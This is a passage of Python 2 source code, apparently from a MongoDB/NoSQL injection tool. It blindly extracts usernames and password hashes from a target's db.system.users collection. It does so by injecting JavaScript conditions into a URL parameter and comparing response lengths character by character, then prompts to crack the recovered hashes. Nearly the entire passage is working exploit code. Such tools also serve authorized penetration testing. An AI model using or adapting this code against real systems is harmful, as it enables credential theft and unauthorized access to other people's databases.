                    req = urllib2.Request(usrUri, None, requestHeaders)
                    lenUri = int(len(getResponseBodyHandlingErrors(req)))

                    if lenUri == baseLen:
                        # Got the right number of characters
                        charCountUsr = True

                    else:
                        usrChars += 1

                while  rightCharsUsr < usrChars:
                    usrUri = uriArray[16].replace("---","var usr = db.system.users.findOne(); if (usr.user.charAt(" + str(rightCharsUsr) + ") == '"+ chars[charCounterUsr] + "') { return true; } var dum='a" + "&")

                    req = urllib2.Request(usrUri, None, requestHeaders)
                    lenUri = int(len(getResponseBodyHandlingErrors(req)))

                    if lenUri == baseLen:
                        username = username + chars[charCounterUsr]
                        #print username
                        rightCharsUsr += 1
                        charCounterUsr = 0

                    else:
                        charCounterUsr += 1

                retrUsers += 1
                users.append(username)
                # reinitialize all variables and get ready to do it again
                #print str(retrUsers)
                #print str(users)
                charCountUsr = False
                rightCharsUsr = 0
                usrChars = 0
                username = ""

                while rightCharsHash < 32:  #Hash length is static
                    hashUri = uriArray[16].replace("---","var usr = db.system.users.findOne(); if (usr.pwd.charAt(" + str(rightCharsHash) + ") == '"+ chars[charCounterHash] + "') { return true; } var dum='a" + "&")

                    req = urllib2.Request(hashUri, None, requestHeaders)
                    lenUri = int(len(getResponseBodyHandlingErrors(req)))

                    if lenUri == baseLen:
                        pwdHash = pwdHash + chars[charCounterHash]
                        #print pwdHash
                        rightCharsHash += 1
                        charCounterHash = 0

                    else:
                        charCounterHash += 1

                hashes.append(pwdHash)
                print "Got user:hash " + users[0] + ":" + hashes[0]
                # reinitialize all variables and get ready to do it again
                charCounterHash = 0
                rightCharsHash = 0
                pwdHash = ""
            else:
                while charCountUsr == False:
                    # different query to get the first user vs. others
                    usrUri = uriArray[16].replace("---","var usr = db.system.users.findOne({user:{$nin:" + str(users) + "}}); if (usr.user.length == " + str(usrChars) + ") { return true; } var dum='a" + "&")

                    req = urllib2.Request(usrUri, None, requestHeaders)
                    lenUri = int(len(getResponseBodyHandlingErrors(req)))

                    if lenUri == baseLen:
                        # Got the right number of characters
                        charCountUsr = True

                    else:
                        usrChars += 1

                while  rightCharsUsr < usrChars:
                    usrUri = uriArray[16].replace("---","var usr = db.system.users.findOne({user:{$nin:" + str(users) + "}}); if (usr.user.charAt(" + str(rightCharsUsr) + ") == '"+ chars[charCounterUsr] + "') { return true; } var dum='a" + "&")

                    req = urllib2.Request(usrUri, None, requestHeaders)
                    lenUri = int(len(getResponseBodyHandlingErrors(req)))

                    if lenUri == baseLen:
                        username = username + chars[charCounterUsr]
                        #print username
                        rightCharsUsr += 1
                        charCounterUsr = 0

                    else:
                        charCounterUsr += 1

                retrUsers += 1
                # reinitialize all variables and get ready to do it again

                charCountUsr = False
                rightCharsUsr = 0
                usrChars = 0

                while rightCharsHash < 32:  #Hash length is static
                    hashUri = uriArray[16].replace("---","var usr = db.system.users.findOne({user:{$nin:" + str(users) + "}}); if (usr.pwd.charAt(" + str(rightCharsHash) + ") == '"+ chars[charCounterHash] + "') { return true; } vardum='a" + "&")

                    req = urllib2.Request(hashUri, None, requestHeaders)
                    lenUri = int(len(getResponseBodyHandlingErrors(req)))

                    if lenUri == baseLen:
                        pwdHash = pwdHash + chars[charCounterHash]
                        rightCharsHash += 1
                        charCounterHash = 0

                    else:
                        charCounterHash += 1

                users.append(username)
                hashes.append(pwdHash)
                print "Got user:hash " + users[retrUsers-1] + ":" + hashes[retrUsers-1]
                # reinitialize all variables and get ready to do it again
                username = ""
                charCounterHash = 0
                rightCharsHash = 0
                pwdHash = ""
    crackHash = raw_input("Crack recovered hashes (y/n)?:  ")

    while crackHash.lower() == "y":
        menuItem = 1
        for user in users:
            print str(menuItem) + "-" + user
            menuItem +=1

        userIndex = raw_input("Select user hash to crack: ")
        nsmmongo.passCrack(users[int(userIndex)-1],hashes[int(userIndex)-1])

        crackHash = raw_input("Crack another hash (y/n)?")
    raw_input("Press enter to continue...")
    return
